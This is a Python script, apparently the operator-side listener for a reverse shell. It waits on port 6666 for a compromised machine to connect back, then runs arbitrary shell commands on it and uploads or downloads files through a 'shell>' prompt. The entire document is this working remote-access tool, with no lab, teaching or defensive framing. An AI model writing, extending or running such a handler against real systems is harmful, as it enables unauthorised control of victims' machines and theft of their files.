import socket
from pwn import *
IP = "127.0.0.1"
PORT = 6666

context(arch = 'i386', os = 'linux')


def connect():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.bind((IP, PORT))
    s.listen(1)
    print(f"[?] Listening for connections on {IP}:{PORT}")
    conn, addr = s.accept()
    print(f"[+] We got a connection from {addr}")

    return s, conn

def receive_data(client_socket):
    output = b''
    while True:
        try:
            chunk = client_socket.recv(4096)
            if not chunk:
                break
            output += chunk
        except socket.timeout:
            # No more data available
            break
    return output

def send_file(client_socket, filepath):
    """Upload file to client"""
    try:
        if not os.path.exists(filepath):
            print(f"[!] File not found: {filepath}")
            return False
        
        filesize = os.path.getsize(filepath)
        filename = os.path.basename(filepath)
        
        # Send UPLOAD command with metadata
        metadata = f"UPLOAD|{filename}|{filesize}"
        client_socket.send(metadata.encode('utf-8') + b'\n')
        
        # Wait for acknowledgment
        ack = client_socket.recv(1024).decode('utf-8').strip()
        if ack != "READY":
            print(f"[!] Client not ready: {ack}")
            return False
        
        # Send file data in chunks
        sent = 0
        with open(filepath, 'rb') as f:
            while sent < filesize:
                chunk = f.read(4096)
                if not chunk:
                    break
                client_socket.send(chunk)
                sent += len(chunk)
                
                # Progress indicator
                progress = (sent / filesize) * 100
                sys.stdout.write(f"\r[*] Uploading: {progress:.1f}%")
                sys.stdout.flush()
        
        print(f"\n[+] File uploaded: {filename} ({filesize} bytes)")
        
        # Wait for completion confirmation
        confirm = client_socket.recv(1024).decode('utf-8').strip()
        return confirm == "COMPLETE"
        
    except Exception as e:
        print(f"\n[!] Upload error: {e}")
        return False

def receive_file(client_socket, save_path="."):
    """Download file from client"""
    try:
        # Receive metadata
        metadata = client_socket.recv(1024).decode('utf-8').strip()
        
        if not metadata.startswith("DOWNLOAD|"):
            print(f"[!] Invalid response: {metadata}")
            return False
        
        parts = metadata.split('|')
        filename = parts[1]
        filesize = int(parts[2])
        
        # Send acknowledgment
        client_socket.send(b'READY')
        
        # Receive file data
        filepath = os.path.join(save_path, filename)
        received = 0
        
        with open(filepath, 'wb') as f:
            while received < filesize:
                chunk_size = min(4096, filesize - received)
                chunk = client_socket.recv(chunk_size)
                if not chunk:
                    break
                f.write(chunk)
                received += len(chunk)
                
                # Progress indicator
                progress = (received / filesize) * 100
                sys.stdout.write(f"\r[*] Downloading: {progress:.1f}%")
                sys.stdout.flush()
        
        print(f"\n[+] File downloaded: {filepath} ({filesize} bytes)")
        
        # Send completion confirmation
        client_socket.send(b'COMPLETE')
        return True
        
    except Exception as e:
        print(f"\n[!] Download error: {e}")
        return False

def interactive_shell_manual(client_socket):
    banner = b''
    banner = receive_data(client_socket)
    print(f"[?] Client info: {banner.decode('utf-8')}")
    while True:
        try:
            command = input("shell> ").strip()
            if not command:
                continue
             # Handle upload
            if command.startswith("upload "):
                filepath = command[7:].strip()
                send_file(client_socket, filepath)
                continue
            
            # Handle download
            if command.startswith("download "):
                remote_path = command[9:].strip()
                # Send download request to client
                client_socket.send(f"DOWNLOAD|{remote_path}\n".encode('utf-8'))
                receive_file(client_socket)
                continue
            
            client_socket.send(command.encode("utf-8") + b"\n")
            output = b''
            output = receive_data(client_socket)
            
            if output:
                print(output.decode('utf-8', errors='ignore'), end='')
            else:
                print("[!] No output received")
        except KeyboardInterrupt:
            print("\n[*] Interrupted. Closing connection...")
            client_socket.close()
            break
            
        except Exception as e:
            print(f"[!] Error: {e}")
            break
    
    client_socket.close()
    print("[?] Connection closed")

def interactive_shell_pwn(client_socket):

    # Wrap socket in pwntools tube
    io = remote.fromsocket(client_socket)
    
    print("[*] Interactive shell established. Use Ctrl+D to exit.\n")
    
    # This handles all the interaction automatically
    io.interactive()
    
    io.close()


if __name__ == "__main__":
    server_socket, client_socket = connect()
    client_socket.settimeout(0.5)  # Set timeout to avoid hanging
    interactive_shell_manual(client_socket)
    server_socket.close()